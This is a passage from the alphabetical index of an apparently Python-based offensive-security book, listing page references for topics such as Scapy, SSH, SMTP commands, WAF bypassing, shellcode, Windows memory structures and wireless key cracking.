Scapy UDP, ping [145](#ch05.xhtml_page145), [146](#ch05.xhtml_page146)

Scapy with network, discovery [137](#ch05.xhtml_page137)-[142](#ch05.xhtml_page142)

Scrapy module [227](#ch08.xhtml_page227)-[229](#ch08.xhtml_page229)

Secure Shell, methods

host-based, authenticating [80](#ch03.xhtml_page80)

keyboard, authenticating [81](#ch03.xhtml_page81)

password, authenticating [80](#ch03.xhtml_page80)

public key, authenticating [80](#ch03.xhtml_page80)

Secure Shell (SSH) [80](#ch03.xhtml_page80)-[87](#ch03.xhtml_page87)

segment registers [267](#ch10.xhtml_page267), [268](#ch10.xhtml_page268)

segment registers, types

code, segment [268](#ch10.xhtml_page268)

data, segment [268](#ch10.xhtml_page268)

stack, segment [268](#ch10.xhtml_page268)

shellcode character, removing [293](#ch10.xhtml_page293)-[295](#ch10.xhtml_page295)

Shodan [234](#ch09.xhtml_page234)-[238](#ch09.xhtml_page238)

SMTP [73](#ch03.xhtml_page73)-[76](#ch03.xhtml_page76)

SMTP, commands

AUTH [73](#ch03.xhtml_page73)

DATA [72](#ch03.xhtml_page72)

EXPN [73](#ch03.xhtml_page73)

Hello [72](#ch03.xhtml_page72)

MAIL FROM [72](#ch03.xhtml_page72)

NOOP [73](#ch03.xhtml_page73)

QUIT [72](#ch03.xhtml_page72)

RCPT TO [72](#ch03.xhtml_page72)

REST [72](#ch03.xhtml_page72)

SIZE [73](#ch03.xhtml_page73)

STARTTLS [73](#ch03.xhtml_page73)

VRFY [73](#ch03.xhtml_page73)

SOC, benefits

collaboration, coordinating [167](#ch06.xhtml_page167)

compliance, regulatory [166](#ch06.xhtml_page166)

comprehensive, monitoring [166](#ch06.xhtml_page166)

incident response, managing [166](#ch06.xhtml_page166)

security, awareness [166](#ch06.xhtml_page166)

technologies, utilizing [166](#ch06.xhtml_page166)

threat intelligence, integrating [166](#ch06.xhtml_page166)

social engineering [5](#ch01.xhtml_page5)

social engineering, types

phishing [6](#ch01.xhtml_page6)

pretexting [6](#ch01.xhtml_page6)

tailgating [6](#ch01.xhtml_page6)

vishing [6](#ch01.xhtml_page6)

socket [376](#ch13.xhtml_page376)

Sockets [109](#ch04.xhtml_page109)-[113](#ch04.xhtml_page113)

SOC [166](#ch06.xhtml_page166)

special purpose registers [266](#ch10.xhtml_page266)

SSID with Scapy, using [202](#ch07.xhtml_page202)-[205](#ch07.xhtml_page205)

Stack, playing [282](#ch10.xhtml_page282)

string [255](#ch09.xhtml_page255)

struct [281](#ch10.xhtml_page281)

T

TCP SYN Ping [143](#ch05.xhtml_page143)

Transmission Control Protocol

3-way, handshake [106](#ch04.xhtml_page106)

about [103](#ch04.xhtml_page103), [104](#ch04.xhtml_page104)

functions [104](#ch04.xhtml_page104), [105](#ch04.xhtml_page105)

TXT Files, analyzing [317](#ch11.xhtml_page317)-[322](#ch11.xhtml_page322)

TXT Files, concepts

incident, response [317](#ch11.xhtml_page317)

Malware, analyzing [317](#ch11.xhtml_page317)

U

UDP packet

about [105](#ch04.xhtml_page105)

functions [105](#ch04.xhtml_page105), [106](#ch04.xhtml_page106)

URLs, parsing [215](#ch08.xhtml_page215)-[218](#ch08.xhtml_page218)

V

Vulnerability Assessments (VA) [4](#ch01.xhtml_page4), [5](#ch01.xhtml_page5)

W

WAFs, bypassing [254](#ch09.xhtml_page254)

WAFs, encoding [255](#ch09.xhtml_page255), [256](#ch09.xhtml_page256), [257](#ch09.xhtml_page257)

WAFs [239](#ch09.xhtml_page239)-[241](#ch09.xhtml_page241)

Web Broken Authentication [87](#ch03.xhtml_page87)-[95](#ch03.xhtml_page95)

Windbg [272](#ch10.xhtml_page272)

windows memory structures

about [270](#ch10.xhtml_page270)

DDLs, libraries [279](#ch10.xhtml_page279)

Heap [278](#ch10.xhtml_page278)

kernel, sections [271](#ch10.xhtml_page271)

Process Environment Block [271](#ch10.xhtml_page271)

program image [278](#ch10.xhtml_page278), [279](#ch10.xhtml_page279)

Stack [273](#ch10.xhtml_page273)-[277](#ch10.xhtml_page277)

Thread Environment Block [272](#ch10.xhtml_page272)

Wireless encryption family

WAP2, analyzing [194](#ch07.xhtml_page194)-[197](#ch07.xhtml_page197)

WAP3, utilizing [201](#ch07.xhtml_page201), [202](#ch07.xhtml_page202)

WAP/WAP2 brute, attack [198](#ch07.xhtml_page198)-[201](#ch07.xhtml_page201)

WAP/WAP2, cracking [197](#ch07.xhtml_page197), [198](#ch07.xhtml_page198)

WEP key, cracking [190](#ch07.xhtml_page190)-[194](#ch07.xhtml_page194)

WiFi Protected Access [194](#ch07.xhtml_page194)

Wired Equivalent Privacy [189](#ch07.xhtml_page189), [190](#ch07.xhtml_page190)

Wireless frequency [186](#ch07.xhtml_page186), [187](#ch07.xhtml_page187)

wireless networks [101](#ch04.xhtml_page101), [102](#ch04.xhtml_page102)

X

X64 registers [269](#ch10.xhtml_page269)

X64 registers, capabilities

R8 to R15 [270](#ch10.xhtml_page270)

RAX [269](#ch10.xhtml_page269)

RBP [269](#ch10.xhtml_page269)

RBX [269](#ch10.xhtml_page269)

RCX [269](#ch10.xhtml_page269)

RDI [269](#ch10.xhtml_page269)

RDX [269](#ch10.xhtml_page269)

RSI [269](#ch10.xhtml_page269)

RSP [269](#ch10.xhtml_page269)